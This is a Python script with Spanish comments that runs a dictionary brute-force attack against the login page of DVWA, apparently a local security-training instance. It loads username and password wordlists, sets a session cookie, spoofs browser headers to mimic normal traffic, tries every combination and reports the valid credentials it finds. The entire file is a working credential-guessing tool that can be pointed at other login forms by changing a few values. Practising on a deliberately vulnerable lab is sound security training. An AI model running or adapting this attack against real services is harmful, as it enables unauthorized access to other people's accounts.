import requests
import time
from pathlib import Path

# 1. Configuración de parámetros y objetivos
URL_OBJETIVO = "http://localhost:4280/vulnerabilities/brute/"
PHPSESSID = "b5cbfdede6df4b697a3fe2426cf94961"

# Rutas de los diccionarios definidos
archivo_usuarios ='usuarios.txt'
archivo_passwords ='passwords.txt'

def cargar_datos(ruta):
    try:
        with open(ruta, 'r') as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"Error: No se encontró el archivo en {ruta}")
        return []

# Carga de diccionarios
usuarios = cargar_datos(archivo_usuarios)
passwords = cargar_datos(archivo_passwords)

# 2. Configuración de la sesión y cabeceras
# La cabecera 'Cookie' es vital para mantener la sesión y el nivel de seguridad
session = requests.Session()
session.cookies.set('PHPSESSID', PHPSESSID)
session.cookies.set('security', 'low')

# Cabeceras adicionales para mimetizar el tráfico
headers = {
    'User-Agent': 'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0',
    'Referer': URL_OBJETIVO
}

def ejecutar_ataque():
    print(f"--- Iniciando Fuerza Bruta en DVWA ---")
    print(f"Usuarios: {len(usuarios)} | Contraseñas: {len(passwords)}")
    
    intentos = 0
    encontrados = []
    tiempo_inicio = time.time()

    for usuario in usuarios:
        for password in passwords:
            intentos += 1
            
            # Parámetros enviados vía GET según el formulario de DVWA
            params = {
                'username': usuario,
                'password': password,
                'Login': 'Login'
            }

            try:
                response = session.get(URL_OBJETIVO, params=params, headers=headers)
                
                # Criterio de éxito: presencia del mensaje de bienvenida en el HTML
                if "Welcome to the password protected area" in response.text:
                    tiempo_actual = time.time() - tiempo_inicio
                    print(f"[+] ÉXITO: {usuario}:{password} | Intento: {intentos} | Tiempo: {tiempo_actual:.2f}s")
                    encontrados.append((usuario, password))
                    break # Se encontró la clave del usuario actual, pasar al siguiente
                
            except requests.exceptions.RequestException as e:
                print(f"Error de red: {e}")
                continue

            # Breve pausa para estabilidad del servicio local
            time.sleep(0.05)

    # 3. Resumen de métricas
    tiempo_total = time.time() - tiempo_inicio
    print(f"\n{'='*40}")
    print(f"Ataque Finalizado.")
    print(f"Total de intentos: {intentos}")
    print(f"Tiempo total: {tiempo_total:.2f} segundos")
    print(f"Velocidad: {intentos/tiempo_total:.2f} intentos/seg")
    print(f"Combinaciones válidas halladas: {len(encontrados)}")
    for u, p in encontrados:
        print(f" - {u}:{p}")

if __name__ == "__main__":
    if usuarios and passwords:
        ejecutar_ataque()